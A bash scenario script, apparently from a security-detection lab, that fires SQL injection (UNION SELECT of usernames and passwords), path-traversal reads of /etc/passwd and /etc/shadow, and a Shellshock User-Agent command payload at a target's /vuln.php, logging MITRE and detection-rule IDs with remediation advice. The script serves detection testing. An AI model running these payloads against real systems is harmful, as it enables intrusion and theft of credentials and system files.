#!/usr/bin/env bash
# Scenario 02: Classic Web Exploitation - SQLi, LFI & Shellshock Probe (Difficulty: EASY)
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
source "${SCRIPT_DIR}/../lib_attack.sh" 2>/dev/null || source "${SCRIPT_DIR}/lib_attack.sh"

init_attack_log \
  "02_web_sqli_lfi" \
  "Classic Web Exploitation (SQLi, Path Traversal & Shellshock)" \
  "EASY" \
  "Executes unencoded SQL Injection, Local File Inclusion (/etc/passwd), and Shellshock header probes against /vuln.php." \
  "Sanitize user input in /var/www/html/vuln.php (use prepared statements and whitelist allowed pages), deploy ModSecurity WAF, and enable Active Response on rule 31153."

# Step 1: SQL Injection (Boolean & UNION SELECT)
log_step 1 "T1190" "31103,31106" \
  "SQL Injection via UNION SELECT & OR 1=1 on /vuln.php?id=" \
  "curl -s \"http://${TARGET_IP}/vuln.php?id=1'%20UNION%20SELECT%20null,username,password%20FROM%20users--\""
curl -s "http://${TARGET_IP}/vuln.php?id=1'%20OR%20'1'='1" >/dev/null 2>&1 || true
curl -s "http://${TARGET_IP}/vuln.php?id=1'%20UNION%20SELECT%20null,username,password%20FROM%20users--" >/dev/null 2>&1 || true

# Step 2: Directory Traversal / LFI (/etc/passwd)
log_step 2 "T1190" "31104,31106,31153" \
  "Local File Inclusion (Directory Traversal) reading /etc/passwd and /etc/hosts via /vuln.php?page=" \
  "curl -s \"http://${TARGET_IP}/vuln.php?page=../../../../etc/passwd\""
curl -s "http://${TARGET_IP}/vuln.php?page=../../../../etc/passwd" >/dev/null 2>&1 || true
curl -s "http://${TARGET_IP}/vuln.php?page=../../../../etc/hosts" >/dev/null 2>&1 || true
curl -s "http://${TARGET_IP}/vuln.php?page=../../../../etc/shadow" >/dev/null 2>&1 || true

# Step 3: Shellshock User-Agent probe & anomalous 400 error burst
log_step 3 "T1190" "31168,31101" \
  "Shellshock CGI header injection attempt in User-Agent header" \
  "curl -s -H \"User-Agent: () { :; }; /bin/bash -c 'cat /etc/passwd'\" http://${TARGET_IP}/vuln.php"
curl -s -H "User-Agent: () { :; }; /bin/bash -c 'cat /etc/passwd'" "http://${TARGET_IP}/vuln.php" >/dev/null 2>&1 || true

finalize_attack_log

